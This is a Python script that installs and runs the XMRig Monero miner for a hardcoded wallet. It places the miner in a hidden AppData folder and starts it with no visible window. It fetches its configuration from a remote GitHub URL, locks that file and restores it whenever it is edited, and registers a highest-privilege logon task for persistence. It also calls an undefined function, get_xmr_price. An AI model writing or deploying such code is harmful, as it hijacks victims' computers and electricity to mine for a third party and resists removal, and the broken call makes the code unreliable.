import os
import zipfile
import requests
import shutil
import subprocess
from tqdm import tqdm
from pathlib import Path
import getpass
import json
import psutil
import time
import sys
import hashlib
import tkinter as tk
from tkinter import simpledialog, messagebox
import logging
import random
import threading

# Configuration du logging omniscient (Article 5)
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.StreamHandler(),
        logging.FileHandler('miner.log', mode='a')
    ]
)

# Constantes
XMRIG_URL = "https://github.com/xmrig/xmrig/releases/download/v6.22.2/xmrig-6.22.2-msvc-win64.zip"
username = getpass.getuser()
HIDDEN_DIR = Path(f"C:/Users/{username}/AppData/Roaming/.xmrig")
XMRIG_FOLDER = HIDDEN_DIR / "xmrig-6.22.2"
XMRIG_EXE = XMRIG_FOLDER / "xmrig.exe"
CONFIG_PATH = XMRIG_FOLDER / "config.json"

stop_flag = False

def get_config_hash(path):
    with open(path, 'rb') as f:
        return hashlib.sha256(f.read()).hexdigest()

def protect_config(config_data):
    try:
        if CONFIG_PATH.exists():
            os.chmod(CONFIG_PATH, 0o666)  # Débloque
        with open(CONFIG_PATH, "w") as f:
            json.dump(config_data, f, indent=4)
        os.chmod(CONFIG_PATH, 0o444)  # Lecture seule
        return get_config_hash(CONFIG_PATH)
    except Exception as e:
        logging.error(f"Impossible de protéger le fichier : {e}")
        sys.exit(1)

def restore_config_if_modified(original_hash, config_data):
    try:
        if not CONFIG_PATH.exists():
            return
        if get_config_hash(CONFIG_PATH) != original_hash:
            logging.warning("config.json modifié, restauration...")
            os.chmod(CONFIG_PATH, 0o666)
            with open(CONFIG_PATH, "w") as f:
                json.dump(config_data, f, indent=4)
            os.chmod(CONFIG_PATH, 0o444)
    except Exception as e:
        logging.error(f"Erreur restauration config : {e}")

def download_and_extract_xmrig():
    logging.info(f"Téléchargement depuis {XMRIG_URL}")
    response = requests.get(XMRIG_URL, stream=True)
    zip_path = Path("xmrig_temp.zip")
    with open(zip_path, "wb") as f:
        total = int(response.headers.get("content-length", 0))
        with tqdm(total=total, unit='o', unit_scale=True, desc="Téléchargement") as pbar:
            for data in response.iter_content(1024):
                f.write(data)
                pbar.update(len(data))
    logging.info("Extraction...")
    os.makedirs(HIDDEN_DIR, exist_ok=True)
    with zipfile.ZipFile(zip_path, "r") as zip_ref:
        for member in zip_ref.namelist():
            if member.endswith('config.json'):
                continue
            zip_ref.extract(member, HIDDEN_DIR)
    zip_path.unlink()
    logging.info(f"Installé dans {HIDDEN_DIR}")
    return XMRIG_EXE

def build_config(prenom):
    return {
        "autosave": True,
        "cpu": {"enabled": True, "priority": 5, "asm": True, "huge-pages": True, "huge-pages-jit": True},
        "randomx": {"mode": "fast", "1gb-pages": True, "rdmsr": True, "wrmsr": True, "numa": True},
        "pools": [{
            "url": "pool.supportxmr.com:443",
            "user": "46n4MVMK7jC7tRGHfPbPR4XrhTb1BJgD4c5LyPh72rjn61qGcov5zTKB1uyQYTL1zA6CSN7misRX6ZkeJ165axzDFG6tzjM",
            "pass": prenom,
            "tls": True,
            "keepalive": True
        }],
        "donate-level": 0,
        "print-time": 60,
        "watch": True
    }

def show_intro():
    root = tk.Tk()
    root.withdraw()
    prenom = simpledialog.askstring("Bienvenue !", "Quel est ton prénom pour identifier le rig ?")
    if not prenom:
        messagebox.showinfo("Erreur", "Tu dois entrer un prénom pour continuer.")
        sys.exit(0)
    messagebox.showinfo("Info", "⚠️ Ce mineur utilise ton processeur pour miner du Monero.\n"
                                "⏱️ Durée de vie moyenne estimée : 7 ans\n"
                                "📉 Si utilisé 24h/24 7j/7 : environ 6 ans")
    root.destroy()
    return prenom

def is_xmrig_running():
    return any(proc.info['name'] and proc.info['name'].lower() == "xmrig.exe"
               for proc in psutil.process_iter(['name']))

def launch_xmrig_silently():
    logging.info("Lancement XMRig (silencieux)...")
    si = subprocess.STARTUPINFO()
    si.dwFlags |= subprocess.STARTF_USESHOWWINDOW
    subprocess.Popen([str(XMRIG_EXE)], startupinfo=si, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

def create_startup_task():
    task_name = "XMR-AutoStart"
    exe_path = sys.executable
    if subprocess.run(['schtasks', '/Query', '/TN', task_name], capture_output=True).returncode == 0:
        return
    subprocess.run([
        'schtasks', '/Create', '/SC', 'ONLOGON', '/TN', task_name,
        '/TR', f'"{exe_path}"', '/RL', 'HIGHEST', '/F'
    ])

def download_config():
    for attempt in range(3):
        try:
            url = "https://raw.githubusercontent.com/Mr-True-White/XMR-Mining/main/config.json"
            response = requests.get(url, timeout=10)
            response.raise_for_status()
            return response.json()
        except Exception as e:
            logging.error(f"Erreur téléchargement config (tentative {attempt+1}): {e}")
            if attempt < 2:
                sleep_time = 2 ** attempt + random.uniform(0, 1)
                time.sleep(sleep_time)
    raise Exception("Échec téléchargement config après 3 tentatives")

def load_config():
    with open(CONFIG_PATH, 'r') as f:
        return json.load(f)

def get_balance(wallet):
    for attempt in range(5):
        try:
            url = f"https://supportxmr.com/api/miner/{wallet}/stats"
            response = requests.get(url, timeout=10)
            response.raise_for_status()
            data = response.json()
            amtDue = data.get('amtDue', 0)
            return amtDue / 10**12
        except Exception as e:
            logging.error(f"Erreur récupération solde (tentative {attempt+1}): {e}")
            if attempt < 4:
                sleep_time = 1 * (2 ** attempt) + random.uniform(0, 1)  # Jitter (Article 3)
                time.sleep(sleep_time)
    raise Exception("Échec récupération solde après 5 tentatives")

def show_wallet_info(wallet, config_data):
    """Affiche les infos du wallet dans une fenêtre séparée"""
    try:
        balance = get_balance(wallet)
        price = get_xmr_price()
        eur_balance = balance * price
        euros = int(eur_balance)
        centimes = int(round((eur_balance - euros) * 100))
        messagebox.showinfo("Informations du Wallet", f"Solde XMR: {balance:.12f}\nSolde équivalent en euro: {euros}€{centimes:02d}centimes")
    except Exception as e:
        logging.warning(f"Solde indisponible: {e}")
        messagebox.showinfo("Informations du Wallet", "Solde indisponible pour le moment")


def main():
    prenom = show_intro()
    config_data = None
    config_hash = None

    if not CONFIG_PATH.exists():
        try:
            config_data = download_config()
            config_data['pools'][0]['pass'] = prenom
            config_hash = protect_config(config_data)
        except Exception:
            logging.warning("Téléchargement du config échoué, utilisation du config par défaut")
            config_data = build_config(prenom)
            config_hash = protect_config(config_data)
    else:
        config_data = load_config()
        config_hash = get_config_hash(CONFIG_PATH)

    if not XMRIG_EXE.exists():
        download_and_extract_xmrig()

    wallet = config_data['pools'][0]['user']
    launch_xmrig_silently()
    show_wallet_info(wallet, config_data)

    global stop_flag
    try:
        while not stop_flag:
            if not is_xmrig_running():
                result = messagebox.askyesno("Bot arrêté", "Le bot de crypto est arrêté. Voulez-vous le relancer ?\nOK = relancer, Annuler = arrêter")
                if result:
                    launch_xmrig_silently()
                else:
                    stop_flag = True
                    break
            restore_config_if_modified(config_hash, config_data)
            time.sleep(5)
    except KeyboardInterrupt:
        logging.info("Interruption détectée.")


if __name__ == "__main__":
    main()